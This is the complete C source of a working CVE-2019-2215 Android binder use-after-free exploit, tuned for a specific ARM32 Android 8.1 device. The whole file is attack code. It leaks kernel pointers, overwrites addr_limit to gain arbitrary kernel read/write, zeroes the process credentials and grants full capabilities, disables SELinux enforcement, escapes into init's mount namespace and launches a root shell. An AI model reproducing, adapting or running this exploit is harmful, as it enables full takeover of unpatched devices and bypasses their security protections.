// CVE-2019-2215 ARM32 TEMPORARY root exploit
// Target: Moaan SR9 (EPD101), Allwinner B300, Android 8.1, kernel 4.9.56 armv7l
// Based on Beltzac/le1-root (MT6580 3.18.79) and flipphoneguy/root-sonim-xp3800.
//
// TEMPORARY root only: nothing is written to /system, no daemon installed, no
// boot hook. Root lives in this process (and children) until reboot.
//
// Single-core adaptation: the clobber primitive uses a deterministic pipe
// handshake (like the leak) instead of a busy-wait race, so it converges on a
// 1-CPU device.
//
// Chain: leak task_struct -> read thread_info(stack) -> clobber addr_limit ->
//        arbitrary kernel R/W via pipe -> find+zero cred, set caps ->
//        disable SELinux -> setns(init mnt) -> root shell.

#define _GNU_SOURCE
#include <time.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <fcntl.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <errno.h>
#include <stdarg.h>
#include <sched.h>
#include <sys/stat.h>
#include <signal.h>

#define BINDER_THREAD_EXIT 0x40046208ul
#define BINDER_SET_MAX_THREADS 0x40046205ul

// Android 8.1 binder (verified identical on 3.18/4.9): binder_error=16 bytes.
#define BINDER_THREAD_SZ 0x134
#define WAITQUEUE_OFFSET 0x50
#define IOVEC_ARRAY_SZ (BINDER_THREAD_SZ / 8)      // 38
#define IOVEC_INDX_FOR_WQ (WAITQUEUE_OFFSET / 8)   // 10
#define PAGE 0x1000ul

// Standard ARM32 (VMSPLIT_3G, !THREAD_INFO_IN_TASK):
#define OFFSET__task_struct__stack 0x004
#define OFFSET__task_struct__cred  0x39C   // 3.18 value; optional, find_cred() recovers
#define OFFSET__thread_info__addr_limit 0x008
#define OFFSET__thread_info__task  0x00C   // back-pointer used for verification
#define OFFSET__cred__security     0x64    // struct cred -> void *security
#define OFFSET__task_security__sid 0x04    // task_security_struct -> sid

static int quiet = 0;

static void message(const char *fmt, ...) {
    if (quiet) return;
    va_list ap; va_start(ap, fmt);
    vfprintf(stderr, fmt, ap); va_end(ap);
    fputc('\n', stderr);
    fflush(stderr);
}

static void error(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    vfprintf(stderr, fmt, ap); va_end(ap);
    fprintf(stderr, ": %s\n", errno ? strerror(errno) : "error");
    fflush(stderr);
    _exit(1);
}

static void pin_cpu(int cpu) {
    unsigned long mask = 1UL << cpu;
    syscall(__NR_sched_setaffinity, 0, sizeof(mask), &mask);
}

static int isKernelPointer(unsigned long p) {
    return p >= 0xc0008000ul && p < 0xf0000000ul;
}

// Deterministic pipe handshake: wait until read-end holds exactly `expected`
// bytes (proves the peer is parked at the intended iovec), settle, re-confirm.
static int wait_pipe_bytes(int rfd, int expected) {
    for (int i = 0; i < 10000; i++) {           // 10s max
        int avail = 0;
        if (ioctl(rfd, FIONREAD, &avail) == 0 && avail == expected) {
            usleep(20000);
            if (ioctl(rfd, FIONREAD, &avail) == 0 && avail == expected)
                return 0;
        }
        usleep(1000);
    }
    return -1;
}

// ===== Clobber (arbitrary kernel write) — deterministic, single-core safe =====
// parent: BINDER_THREAD_EXIT then readv. iov[8]+[9] consume 8192-12 padding,
//   iov[10]={NULL,0} skipped, iov[11]=28 bytes (12 pre-UAF + 16 clobber).
// helper: writes exactly pipeCapacity(8192) padding -> parent drains it and
//   parks at iov[11] (12 consumed). After child fires the UAF and signals,
//   helper writes the 16-byte clobber + payload + canary.
// child: waits for padding-written signal, waits for pipe to drain to 0 (parent
//   parked at iov[11]), fires EPOLL_CTL_DEL (UAF), signals helper to continue.
// The UAF rewrites iov[11].iov_base=slab+0x54; the 16 clobber bytes land at
//   slab+0x60 = &iov[12], replacing iov[12]/[13] -> arbitrary kernel write.
static int clobber_data(unsigned long payloadAddress, const void *payload,
                        unsigned long payloadLength) {
    int binder_fd = open("/dev/binder", O_RDONLY);
    if (binder_fd < 0) return 0;
    int epfd = epoll_create(1000);
    struct epoll_event event = {.events = EPOLLIN};
    int max_threads = 2;
    ioctl(binder_fd, BINDER_SET_MAX_THREADS, &max_threads);
    epoll_ctl(epfd, EPOLL_CTL_ADD, binder_fd, &event);

    unsigned long pipeCapacity = 2 * PAGE;
    unsigned long preUafBytes = 12;
    unsigned long paddingSize = pipeCapacity - preUafBytes;   // 8180
    unsigned long clobberSize = 16;

    static unsigned long testDatum;
    testDatum = 0;
    unsigned long testValue = 0xABCD5678ul;

    char *dummyBuffer = calloc(1, PAGE);
    struct iovec iov[IOVEC_ARRAY_SZ];
    memset(iov, 0, sizeof(iov));
    iov[IOVEC_INDX_FOR_WQ - 2].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ - 2].iov_len = PAGE;
    iov[IOVEC_INDX_FOR_WQ - 1].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ - 1].iov_len = paddingSize - PAGE;
    iov[IOVEC_INDX_FOR_WQ].iov_base = NULL;
    iov[IOVEC_INDX_FOR_WQ].iov_len = 0;
    iov[IOVEC_INDX_FOR_WQ + 1].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ + 1].iov_len = preUafBytes + clobberSize;   // 28
    iov[IOVEC_INDX_FOR_WQ + 2].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ + 2].iov_len = payloadLength;
    iov[IOVEC_INDX_FOR_WQ + 3].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ + 3].iov_len = 4;

    int pipefd[2]; pipe(pipefd);
    fcntl(pipefd[0], F_SETPIPE_SZ, pipeCapacity);
    fcntl(pipefd[1], F_SETPIPE_SZ, pipeCapacity);
    int sigfd[2];  pipe(sigfd);    // parent -> child: entering readv
    int goPipe[2]; pipe(goPipe);   // child -> helper: UAF fired, feed data

    unsigned char clobber[16];
    memcpy(clobber + 0, &payloadAddress, 4);
    memcpy(clobber + 4, &payloadLength, 4);
    unsigned long testAddr = (unsigned long)&testDatum;
    unsigned long testLen = 4;
    memcpy(clobber + 8, &testAddr, 4);
    memcpy(clobber + 12, &testLen, 4);

    // helperBuf: [8180 pad][12 pad][16 clobber][payload][4 canary].
    // iov[11] (28 bytes) is written to slab+0x54 once corrupted; its last 16
    // bytes (the clobber) land at slab+0x60 = &iov[12].
    unsigned long helperTotal = paddingSize + preUafBytes + clobberSize + payloadLength + 4;
    unsigned char *helperBuf = calloc(1, helperTotal);
    unsigned long pos = paddingSize + preUafBytes;            // 8192
    memcpy(helperBuf + pos, clobber, clobberSize); pos += clobberSize;
    memcpy(helperBuf + pos, payload, payloadLength); pos += payloadLength;
    memcpy(helperBuf + pos, &testValue, 4);

    pid_t helper = fork();
    if (helper == 0) {
        pin_cpu(0);
        prctl(PR_SET_PDEATHSIG, 9);
        close(pipefd[0]); close(sigfd[0]); close(sigfd[1]); close(goPipe[1]);
        char g; read(goPipe[0], &g, 1);             // wait until UAF fired
        close(goPipe[0]);
        write(pipefd[1], helperBuf, helperTotal);   // feed padding+clobber+payload
        close(pipefd[1]);
        _exit(0);
    }

    pid_t child = fork();
    if (child == 0) {
        pin_cpu(0);
        prctl(PR_SET_PDEATHSIG, 9);
        close(pipefd[0]); close(pipefd[1]); close(sigfd[1]); close(goPipe[0]);
        char s; read(sigfd[0], &s, 1);              // parent is entering readv
        close(sigfd[0]);
        usleep(30000);   // readv copies iovec into the slab, then blocks (empty pipe)
        epoll_ctl(epfd, EPOLL_CTL_DEL, binder_fd, &event);   // UAF corrupts iov[11]
        write(goPipe[1], "G", 1);                   // let helper feed the data
        close(goPipe[1]);
        _exit(0);
    }

    close(pipefd[1]); close(sigfd[0]); close(goPipe[0]); close(goPipe[1]);
    pin_cpu(0);
    ioctl(binder_fd, BINDER_THREAD_EXIT, NULL);     // free binder_thread slab
    write(sigfd[1], "X", 1);
    close(sigfd[1]);
    alarm(8);
    // Pipe is EMPTY: readv copies the iovec into the (reused) slab, then blocks
    // at iov[0] (ret==0). The child fires the UAF while we are parked here.
    readv(pipefd[0], iov, IOVEC_ARRAY_SZ);
    alarm(0);

    close(pipefd[0]);
    int st;
    waitpid(helper, &st, 0);
    waitpid(child, &st, 0);
    close(binder_fd); close(epfd);
    free(dummyBuffer); free(helperBuf);
    return testDatum == testValue;
}

static int clobber_with_retry(unsigned long addr, const void *data, unsigned long len) {
    for (int attempt = 0; attempt < 12; attempt++) {
        if (clobber_data(addr, data, len)) {
            message("  clobber OK (attempt %d)", attempt + 1);
            return 1;
        }
        message("  clobber attempt %d failed", attempt + 1);
    }
    return 0;
}

// ===== Phase 1: leak task_struct (deterministic writev pipe-blocking) =====
static int leak_phase1(unsigned long *task_out) {
    pin_cpu(0);
    int binder_fd = open("/dev/binder", O_RDONLY);
    if (binder_fd < 0) return 0;
    int epfd = epoll_create(1000);
    struct epoll_event event = {.events = EPOLLIN};
    int max_threads = 2;
    ioctl(binder_fd, BINDER_SET_MAX_THREADS, &max_threads);
    epoll_ctl(epfd, EPOLL_CTL_ADD, binder_fd, &event);

    unsigned long pipeCapacity = 2 * PAGE;
    unsigned long preUafBytes = 1;
    unsigned long paddingSize = pipeCapacity - preUafBytes;
    unsigned long minimumLeak = BINDER_THREAD_SZ - (WAITQUEUE_OFFSET + 4);
    unsigned long leakLen = preUafBytes + minimumLeak;

    char *dummyBuffer = calloc(1, PAGE);
    struct iovec iov[IOVEC_ARRAY_SZ];
    memset(iov, 0, sizeof(iov));
    iov[IOVEC_INDX_FOR_WQ - 2].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ - 2].iov_len = PAGE;
    iov[IOVEC_INDX_FOR_WQ - 1].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ - 1].iov_len = paddingSize - PAGE;
    iov[IOVEC_INDX_FOR_WQ].iov_base = NULL;
    iov[IOVEC_INDX_FOR_WQ].iov_len = 0;
    iov[IOVEC_INDX_FOR_WQ + 1].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ + 1].iov_len = leakLen;

    int pipefd[2]; pipe(pipefd);
    fcntl(pipefd[0], F_SETPIPE_SZ, pipeCapacity);
    fcntl(pipefd[1], F_SETPIPE_SZ, pipeCapacity);
    int leakPipe[2]; pipe(leakPipe);

    pid_t child = fork();
    if (child == 0) {
        pin_cpu(0);
        prctl(PR_SET_PDEATHSIG, 9);
        close(pipefd[1]); close(leakPipe[0]);
        alarm(8);
        if (wait_pipe_bytes(pipefd[0], (int)pipeCapacity) != 0) _exit(2);
        epoll_ctl(epfd, EPOLL_CTL_DEL, binder_fd, &event);   // UAF
        unsigned long readSz = pipeCapacity + leakLen;
        unsigned char *buffer = malloc(readSz);
        ssize_t got = read(pipefd[0], buffer, readSz);
        unsigned long task = 0;
        if (got > (ssize_t)pipeCapacity) {
            unsigned char *kern = buffer + pipeCapacity;
            unsigned long kernLen = got - pipeCapacity;
            unsigned long taskOff = (BINDER_THREAD_SZ - 4) - (WAITQUEUE_OFFSET + 4) - preUafBytes;
            if (kernLen >= taskOff + 4) memcpy(&task, kern + taskOff, 4);
        }
        write(leakPipe[1], &task, 4);
        char drain[PAGE];
        while (read(pipefd[0], drain, PAGE) > 0) {}
        close(pipefd[0]); close(leakPipe[1]);
        free(buffer);
        _exit(0);
    }
    close(pipefd[0]); close(leakPipe[1]);
    ioctl(binder_fd, BINDER_THREAD_EXIT, NULL);
    alarm(8);
    writev(pipefd[1], iov, IOVEC_ARRAY_SZ);
    alarm(0);
    close(pipefd[1]);
    unsigned long task = 0;
    read(leakPipe[0], &task, 4);
    close(leakPipe[0]);
    int st; wait(&st);
    close(binder_fd); close(epfd);
    free(dummyBuffer);
    *task_out = task;
    return isKernelPointer(task);
}

// ===== Phase 2: leak slab, clobber iov[12]/[13] to read stack(+cred) =====
static int leak_phase2(unsigned long task_struct_ptr, unsigned long *stack_out,
                       unsigned long *cred_out) {
    pin_cpu(0);
    int binder_fd = open("/dev/binder", O_RDONLY);
    if (binder_fd < 0) return 0;
    int epfd = epoll_create(1000);
    struct epoll_event event = {.events = EPOLLIN};
    int max_threads = 2;
    ioctl(binder_fd, BINDER_SET_MAX_THREADS, &max_threads);
    epoll_ctl(epfd, EPOLL_CTL_ADD, binder_fd, &event);

    unsigned long pipeCapacity = 2 * PAGE;
    unsigned long preUafBytes = 1;
    unsigned long paddingSize = pipeCapacity - preUafBytes;
    unsigned long minimumLeak = BINDER_THREAD_SZ - (WAITQUEUE_OFFSET + 4);
    unsigned long extraSlabRead = pipeCapacity * 4;
    unsigned long iov11Len = preUafBytes + minimumLeak + extraSlabRead;

    char *dummyBuffer = calloc(1, PAGE);
    struct iovec iov[IOVEC_ARRAY_SZ];
    memset(iov, 0, sizeof(iov));
    iov[IOVEC_INDX_FOR_WQ - 2].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ - 2].iov_len = PAGE;
    iov[IOVEC_INDX_FOR_WQ - 1].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ - 1].iov_len = paddingSize - PAGE;
    iov[IOVEC_INDX_FOR_WQ].iov_base = NULL;
    iov[IOVEC_INDX_FOR_WQ].iov_len = 0;
    iov[IOVEC_INDX_FOR_WQ + 1].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ + 1].iov_len = iov11Len;
    iov[IOVEC_INDX_FOR_WQ + 2].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ + 2].iov_len = 4;
    iov[IOVEC_INDX_FOR_WQ + 3].iov_base = dummyBuffer;
    iov[IOVEC_INDX_FOR_WQ + 3].iov_len = 4;

    int pipefd[2]; pipe(pipefd);
    fcntl(pipefd[0], F_SETPIPE_SZ, pipeCapacity);
    fcntl(pipefd[1], F_SETPIPE_SZ, pipeCapacity);
    int leakPipe[2]; pipe(leakPipe);

    pid_t child = fork();
    if (child == 0) {
        pin_cpu(0);
        prctl(PR_SET_PDEATHSIG, 9);
        close(pipefd[1]); close(leakPipe[0]);
        alarm(25);
        if (wait_pipe_bytes(pipefd[0], (int)pipeCapacity) != 0) _exit(2);
        epoll_ctl(epfd, EPOLL_CTL_DEL, binder_fd, &event);   // UAF
        unsigned long size1 = pipeCapacity + minimumLeak;
        unsigned char *buffer = malloc(size1 + PAGE);
        ssize_t got = read(pipefd[0], buffer, size1);
        unsigned long slab_addr = 0;
        if (got >= (ssize_t)size1) {
            unsigned char *kern = buffer + pipeCapacity;
            unsigned long listPrev = 0;
            memcpy(&listPrev, kern + 3, 4);
            if (isKernelPointer(listPrev)) slab_addr = listPrev - (WAITQUEUE_OFFSET + 4);
        }
        if (slab_addr == 0) {
            unsigned long zero = 0;
            write(leakPipe[1], &zero, 4); write(leakPipe[1], &zero, 4);
            close(leakPipe[1]); _exit(1);
        }
        message("  phase2: slab=0x%08lx", slab_addr);
        unsigned long new_iovecs[4] = {
            task_struct_ptr + OFFSET__task_struct__stack, 4,
            task_struct_ptr + OFFSET__task_struct__cred,  4,
        };
        if (!clobber_with_retry(slab_addr + 0x60, new_iovecs, sizeof(new_iovecs))) {
            unsigned long zero = 0;
            write(leakPipe[1], &zero, 4); write(leakPipe[1], &zero, 4);
            close(leakPipe[1]); _exit(1);
        }
        unsigned long remaining = iov11Len - preUafBytes - minimumLeak;
        unsigned char *drain = malloc(remaining + 16);
        ssize_t drained = 0;
        while (drained < (ssize_t)remaining) {
            ssize_t r = read(pipefd[0], drain + drained, remaining - drained);
            if (r <= 0) break;
            drained += r;
        }
        unsigned long stack_ptr = 0, cred_ptr = 0;
        read(pipefd[0], &stack_ptr, 4);
        read(pipefd[0], &cred_ptr, 4);
        write(leakPipe[1], &stack_ptr, 4);
        write(leakPipe[1], &cred_ptr, 4);
        char d[PAGE];
        while (read(pipefd[0], d, PAGE) > 0) {}
        close(pipefd[0]); close(leakPipe[1]);
        free(buffer); free(drain);
        _exit(0);
    }
    close(pipefd[0]); close(leakPipe[1]);
    ioctl(binder_fd, BINDER_THREAD_EXIT, NULL);
    alarm(10);
    writev(pipefd[1], iov, IOVEC_ARRAY_SZ);
    alarm(0);
    close(pipefd[1]);
    unsigned long stack = 0, cred = 0;
    read(leakPipe[0], &stack, 4);
    read(leakPipe[0], &cred, 4);
    close(leakPipe[0]);
    int st; wait(&st);
    close(binder_fd); close(epfd);
    free(dummyBuffer);
    *stack_out = stack;
    *cred_out = cred;
    return isKernelPointer(stack);
}

// Arbitrary kernel R/W after addr_limit bypass (pipe copy_{from,to}_user).
static void kernel_read(unsigned long kaddr, void *buf, unsigned long len) {
    int p[2]; pipe(p);
    write(p[1], (void*)kaddr, len);
    read(p[0], buf, len);
    close(p[0]); close(p[1]);
}
static void kernel_write(unsigned long kaddr, const void *buf, unsigned long len) {
    int p[2]; pipe(p);
    write(p[1], buf, len);
    read(p[0], (void*)kaddr, len);
    close(p[0]); close(p[1]);
}

// Find our cred by scanning task_struct for a pointer whose uid+gid match us.
static unsigned long find_cred(unsigned long task_struct_ptr) {
    unsigned char buf[PAGE];
    kernel_read(task_struct_ptr, buf, PAGE);
    unsigned int myuid = getuid(), mygid = getgid();
    for (int off = 0; off < PAGE - 8; off += 4) {
        unsigned long cand = *(unsigned long*)(buf + off);
        if (isKernelPointer(cand)) {
            unsigned int uid = 0xffffffff, gid = 0xffffffff;
            kernel_read(cand + 4, &uid, 4);
            kernel_read(cand + 8, &gid, 4);
            if (uid == myuid && gid == mygid) return cand;
        }
    }
    return 0;
}

// Disable SELinux: prefer global (kallsyms now readable as root), else change
// this process's SID to kernel (unconfined). Best-effort, never fatal.
static void disable_selinux(unsigned long cred) {
    // (a) try global: read selinux_enforcing address from kallsyms as root
    FILE *f = fopen("/proc/kallsyms", "r");
    if (f) {
        char line[256]; unsigned long addr = 0;
        while (fgets(line, sizeof(line), f)) {
            if (strstr(line, " selinux_enforcing")) {
                addr = strtoul(line, NULL, 16);
                break;
            }
        }
        fclose(f);
        if (addr) {
            unsigned int zero = 0;
            kernel_write(addr, &zero, 4);
            message("SELinux: wrote 0 to selinux_enforcing @0x%08lx", addr);
            return;
        }
    }
    // (b) fallback: set our task_security_struct->sid = 1 (kernel, unconfined)
    unsigned long security = 0;
    kernel_read(cred + OFFSET__cred__security, &security, 4);
    if (isKernelPointer(security)) {
        unsigned int osid = 0, sid = 0;
        kernel_read(security + 0, &osid, 4);
        kernel_read(security + OFFSET__task_security__sid, &sid, 4);
        if (osid < 0x10000 && sid > 0 && sid < 0x10000) {
            unsigned int kernel_sid = 1;
            kernel_write(security + OFFSET__task_security__sid, &kernel_sid, 4);
            message("SELinux: sid %u -> 1 (kernel/unconfined)", sid);
        } else {
            message("SELinux: security blob unexpected (osid=%u sid=%u), skipped", osid, sid);
        }
    } else {
        message("SELinux: cred->security not a kernel ptr, skipped");
    }
}

int main(int argc, char **argv) {
    setvbuf(stderr, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);
    alarm(180);   // global watchdog
    message("=== CVE-2019-2215 ARM32 TEMPORARY root (Moaan SR9 / 4.9.56) ===");
    message("uid=%d gid=%d pid=%d", getuid(), getgid(), getpid());

    unsigned long task = 0;
    int ok = 0;
    for (int i = 0; i < 5 && !ok; i++) {
        ok = leak_phase1(&task);
        message("phase1 try %d: task=0x%08lx %s", i + 1, task, ok ? "OK" : "fail");
        if (!ok) sleep(1);
    }
    if (!ok) error("failed to leak task_struct (binder layout mismatch?)");

    unsigned long stack = 0, cred = 0;
    ok = 0;
    for (int i = 0; i < 5 && !ok; i++) {
        ok = leak_phase2(task, &stack, &cred);
        message("phase2 try %d: stack=0x%08lx cred=0x%08lx %s", i + 1, stack, cred, ok ? "OK" : "fail");
        if (!ok) sleep(1);
    }
    if (!ok) error("failed to read task_struct->stack");

    unsigned long addr_limit = stack + OFFSET__thread_info__addr_limit;
    message("thread_info=0x%08lx addr_limit=0x%08lx", stack, addr_limit);
    unsigned long new_limit = 0xFFFFFFFF;
    if (!clobber_with_retry(addr_limit, &new_limit, 4))
        error("failed to clobber addr_limit");
    message("addr_limit clobbered -> arbitrary kernel R/W");

    // Verify R/W works and the leaked task is really ours before touching cred.
    unsigned long stack_check = 0;
    kernel_read(task + OFFSET__task_struct__stack, &stack_check, 4);
    if (stack_check != stack)
        error("verification failed: task->stack mismatch (0x%08lx != 0x%08lx)", stack_check, stack);
    unsigned long ti_task = 0;
    kernel_read(stack + OFFSET__thread_info__task, &ti_task, 4);
    message("verify: thread_info->task=0x%08lx (expect 0x%08lx)", ti_task, task);

    if (!isKernelPointer(cred)) {
        message("cred from phase2 invalid, scanning task_struct...");
        cred = find_cred(task);
        message("cred scan -> 0x%08lx", cred);
    }
    if (!isKernelPointer(cred)) error("failed to locate cred");
    // Confirm it is our cred (uid/gid match) before zeroing.
    unsigned int cuid = 0xffffffff, cgid = 0xffffffff;
    kernel_read(cred + 4, &cuid, 4);
    kernel_read(cred + 8, &cgid, 4);
    if (cuid != (unsigned int)getuid() || cgid != (unsigned int)getgid())
        error("cred uid/gid mismatch (%u/%u), aborting for safety", cuid, cgid);

    unsigned char zeros[32]; memset(zeros, 0, 32);
    kernel_write(cred + 0x004, zeros, 32);          // uid..fsgid = 0
    unsigned char caps[8]; memset(caps, 0xFF, 8);
    kernel_write(cred + 0x028, caps, 8);            // cap_inheritable
    kernel_write(cred + 0x030, caps, 8);            // cap_permitted
    kernel_write(cred + 0x038, caps, 8);            // cap_effective
    kernel_write(cred + 0x040, caps, 8);            // cap_bset
    kernel_write(cred + 0x048, caps, 8);            // cap_ambient
    unsigned long zero32 = 0;
    kernel_write(cred + 0x024, &zero32, 4);         // securebits = 0
    message("cred zeroed + full caps, getuid()=%d", getuid());
    if (getuid() != 0) error("FAILED to get root (uid=%d)", getuid());
    message("*** ROOT ACHIEVED (uid=%d) ***", getuid());

    disable_selinux(cred);

    // Escape to init mount namespace for full filesystem visibility.
    int nsfd = open("/proc/1/ns/mnt", O_RDONLY);
    if (nsfd >= 0) {
        if (setns(nsfd, 0) == 0) message("setns -> init mnt ns OK");
        close(nsfd);
    }

    // Proof / context dump to stderr before handing over the shell.
    message("context: ");
    {
        char cbuf[128] = {0};
        int cfd = open("/proc/self/attr/current", O_RDONLY);
        if (cfd >= 0) { read(cfd, cbuf, sizeof(cbuf)-1); close(cfd); }
        message("%s", cbuf);
    }

    fflush(NULL);
    // Hand over a root shell. With "-c CMD" run a single command; else interactive.
    char *sh = "/system/bin/sh";
    char *envp[] = {
        "PATH=/sbin:/system/sbin:/system/bin:/system/xbin:/vendor/bin:/vendor/xbin",
        "ANDROID_DATA=/data", "ANDROID_ROOT=/system",
        "HOSTNAME=root_by_cve-2019-2215", NULL
    };
    if (argc >= 3 && strcmp(argv[1], "-c") == 0) {
        char *args[] = {sh, "-c", argv[2], NULL};
        execve(sh, args, envp);
    } else {
        char *args[] = {sh, NULL};
        execve(sh, args, envp);
    }
    error("execve shell failed");
    return 1;
}